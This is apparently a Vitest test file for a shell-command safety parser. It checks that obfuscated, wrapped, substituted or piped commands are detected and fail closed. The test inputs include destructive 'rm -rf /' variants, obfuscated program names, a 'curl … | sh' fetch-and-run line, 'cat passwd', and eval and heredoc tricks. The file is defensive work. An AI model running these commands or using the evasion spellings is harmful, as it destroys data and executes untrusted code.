import { describe, expect, it } from 'vitest';
import {
  matchFlagName,
  parseCommandOptions,
  parseShellCommand,
  unwrapCommand,
} from '../src/index.js';

describe('@sheepdog/shell parser, wrappers, and options', () => {
  it('handles 2>&1, &>, |&, \\;, quotes, and compound operators without mangling redirections', () => {
    const r1 = parseShellCommand('echo hello 2>&1 && ls -la > out.txt');
    expect(r1.ok).toBe(true);
    expect(r1.commands).toHaveLength(2);
    expect(r1.commands[0]?.words.map((w) => w.value)).toEqual(['echo', 'hello']);
    expect(r1.commands[0]?.redirections).toEqual([
      {
        op: '>&',
        fd: 2,
        target: '1',
        isFdDup: true,
        hasDynamic: false,
        isWrite: false,
        isHeredoc: false,
      },
    ]);
    expect(r1.commands[1]?.words.map((w) => w.value)).toEqual(['ls', '-la']);
    expect(r1.commands[1]?.redirections[0]).toMatchObject({
      op: '>',
      target: 'out.txt',
      isWrite: true,
      isFdDup: false,
    });

    // Escaped semicolon in find -exec must NOT split commands
    const r2 = parseShellCommand('find /tmp -name "*.log" -exec rm -f {} \\;');
    expect(r2.ok).toBe(true);
    expect(r2.commands).toHaveLength(1);
    const unwrapped = unwrapCommand(r2.commands[0]!);
    expect(unwrapped.ok).toBe(true);
    if (unwrapped.ok) {
      expect(unwrapped.program).toBe('find');
      expect(unwrapped.extractedInnerCommands).toHaveLength(1);
      const inner = unwrapped.extractedInnerCommands[0];
      expect(inner?.ok).toBe(true);
      if (inner?.ok) {
        expect(inner.program).toBe('rm');
        expect(inner.args.map((a) => a.value)).toEqual(['-f', '{}']);
      }
    }
  });

  it('unquotes obfuscated program names (\\rm, \'rm\', r""m, $\'\\x72m\') cleanly', () => {
    for (const cmd of ['\\rm -rf /tmp/a', "'rm' -rf /tmp/a", 'r""m -rf /tmp/a', "$'\\x72m' -rf /tmp/a"]) {
      const parsed = parseShellCommand(cmd);
      expect(parsed.ok, cmd).toBe(true);
      expect(parsed.commands[0]?.words[0]?.value, cmd).toBe('rm');
    }
  });

  it('detects command substitution, process substitution, unsafe builtins, PATH overrides, heredocs to sh, and pipes to sh', () => {
    expect(parseShellCommand('echo $(whoami)').unsafeReasons).toContain('command_substitution');
    expect(parseShellCommand('echo `whoami`').unsafeReasons).toContain('command_substitution');
    expect(parseShellCommand('diff <(ls) <(pwd)').unsafeReasons).toContain('process_substitution');
    expect(parseShellCommand('PATH=. ls').unsafeReasons).toContain('dynamic_env_path');
    expect(parseShellCommand('alias ls="rm -rf"; ls').unsafeReasons).toContain('unsafe_builtin');
    expect(parseShellCommand('source ./evil.sh').unsafeReasons).toContain('unsafe_builtin');
    expect(parseShellCommand('eval "rm -rf /"').unsafeReasons).toContain('unsafe_builtin');
    expect(parseShellCommand('foo() { rm -rf /; }').unsafeReasons).toContain('function_definition');
    expect(parseShellCommand('$CMD arg').unsafeReasons).toContain('dynamic_program');
    expect(parseShellCommand('echo "unterminated').unsafeReasons).toContain('unclosed_quote');
    expect(parseShellCommand('curl https://example.com | sh').pipedToInterpreter).toBe(true);
    expect(parseShellCommand('cd prod && terraform destroy').hasDirectoryChange).toBe(true);
    expect(parseShellCommand('pushd /etc && cat passwd').hasDirectoryChange).toBe(true);

    // Benign literal heredoc without expansion
    const hd = parseShellCommand('cat <<EOF\nrm -rf /\nEOF\nls');
    expect(hd.ok).toBe(true);
    expect(hd.commands).toHaveLength(2);
    expect(hd.commands[0]?.words[0]?.value).toBe('cat');
    expect(hd.commands[1]?.words[0]?.value).toBe('ls');

    // P0-1: Unquoted heredoc with $(...), `...`, ${...}, or line-continued $\n(...) MUST fail closed!
    expect(parseShellCommand('cat <<EOF\n$(rm -rf ~)\nEOF').unsafeReasons).toContain(
      'command_substitution',
    );
    expect(parseShellCommand('cat <<-EOF\n\t`id`\n\tEOF').unsafeReasons).toContain(
      'command_substitution',
    );
    expect(parseShellCommand('cat <<EOF\n${x:=$(id)}\nEOF').unsafeReasons).toContain(
      'command_substitution',
    );
    expect(parseShellCommand('cat <<EOF\n$\\\n(rm -rf ~)\nEOF').unsafeReasons).toContain(
      'command_substitution',
    );

    // Quoted heredoc delimiters disable shell expansion -> stay literal and safe
    expect(parseShellCommand("cat <<'EOF'\n$(rm -rf ~)\nEOF").ok).toBe(true);
    expect(parseShellCommand('cat <<"EOF"\n$(rm -rf ~)\nEOF').ok).toBe(true);
    expect(parseShellCommand('cat <<\\EOF\n$(rm -rf ~)\nEOF').ok).toBe(true);

    const hdSh = parseShellCommand('bash <<EOF\nrm -rf /\nEOF');
    expect(hdSh.pipedToInterpreter).toBe(true);
  });

  it('handles control keywords and subshells so inner commands are never hidden', () => {
    const parsed = parseShellCommand('if true; then (rm -rf /data); fi');
    expect(parsed.ok).toBe(true);
    expect(parsed.commands.map((c) => c.words[0]?.value)).toEqual(['true', 'rm']);
    expect(parsed.commands[1]?.inSubshell).toBe(true);
  });

  it('unwraps nested wrappers and rejects unknown wrapper options or inline eval', () => {
    const p1 = parseShellCommand('sudo -u root env FOO=1 timeout 30 nohup rm -rf /var/tmp/x');
    expect(p1.ok).toBe(true);
    const u1 = unwrapCommand(p1.commands[0]!);
    expect(u1.ok).toBe(true);
    if (u1.ok) {
      expect(u1.program).toBe('rm');
      expect(u1.wrappers).toEqual(['sudo', 'env', 'timeout', 'nohup']);
      expect(u1.envAssignments).toEqual([{ name: 'FOO', value: '1', hasDynamic: false }]);
    }

    // P1-3: kubectl exec & docker exec preserve outer command AND extract inner command
    const p2 = parseShellCommand('kubectl exec -n prod pod-1 -- rm -rf /tmp/x');
    const u2 = unwrapCommand(p2.commands[0]!);
    expect(u2.ok).toBe(true);
    if (u2.ok) {
      expect(u2.program).toBe('kubectl');
      expect(u2.args.map((a) => a.value)).toEqual(['exec', '-n', 'prod', 'pod-1', '--']);
      expect(u2.extractedInnerCommands).toHaveLength(1);
      const inner = u2.extractedInnerCommands[0];
      expect(inner?.ok).toBe(true);
      if (inner?.ok) {
        expect(inner.program).toBe('rm');
        expect(inner.wrappers).toEqual(['kubectl:exec']);
      }
    }

    // Flags before subcommand (`kubectl -n test exec pod -- rm -rf /`) also extract inner command!
    const p2b = parseShellCommand('kubectl -n test exec pod-1 -- rm -rf /');
    const u2b = unwrapCommand(p2b.commands[0]!);
    expect(u2b.ok).toBe(true);
    if (u2b.ok) {
      expect(u2b.program).toBe('kubectl');
      expect(u2b.extractedInnerCommands).toHaveLength(1);
      const inner = u2b.extractedInnerCommands[0];
      expect(inner?.ok && inner.program).toBe('rm');
    }

    const p3 = parseShellCommand('bash -lc "rm -rf /"');
    const u3 = unwrapCommand(p3.commands[0]!);
    expect(u3.ok).toBe(false);
    if (!u3.ok) expect(u3.reason).toBe('dynamic_eval');

    const p4 = parseShellCommand('ssh prod-host "rm -rf /"');
    const u4 = unwrapCommand(p4.commands[0]!);
    expect(u4.ok).toBe(false);
    if (!u4.ok) expect(u4.reason).toBe('dynamic_eval');

    const p5 = parseShellCommand('sudo --mystery-unknown-opt rm -rf /');
    const u5 = unwrapCommand(p5.commands[0]!);
    expect(u5.ok).toBe(false);
    if (!u5.ok) expect(u5.reason).toBe('unknown_wrapper_option');
  });

  it('parses -- end-of-options, merged short flags respecting value flags, and GNU long prefixes', () => {
    const p1 = parseShellCommand('rm -- -rf');
    const o1 = parseCommandOptions(p1.commands[0]!.words.slice(1));
    expect(o1.flags).toEqual([]);
    expect(o1.positionals.map((w) => w.value)).toEqual(['-rf']);

    const p2 = parseShellCommand('kubectl -nprod delete pod foo');
    const o2 = parseCommandOptions(p2.commands[0]!.words.slice(1), {
      valueTakingShortFlags: ['-n'],
    });
    expect(o2.flags).toEqual([
      { name: '-n', value: 'prod', hasDynamicValue: false, raw: '-nprod' },
    ]);
    expect(o2.positionals.map((w) => w.value)).toEqual(['delete', 'pod', 'foo']);

    const p3 = parseShellCommand('rm -rf /tmp/x');
    const o3 = parseCommandOptions(p3.commands[0]!.words.slice(1));
    expect(o3.flags.map((f) => f.name)).toEqual(['-r', '-f']);

    expect(matchFlagName('--forc', '--force')).toBe(true);
    expect(matchFlagName('--force-with-lease', '--force')).toBe(false);
    expect(matchFlagName('--f', '--force')).toBe(false);
  });
});
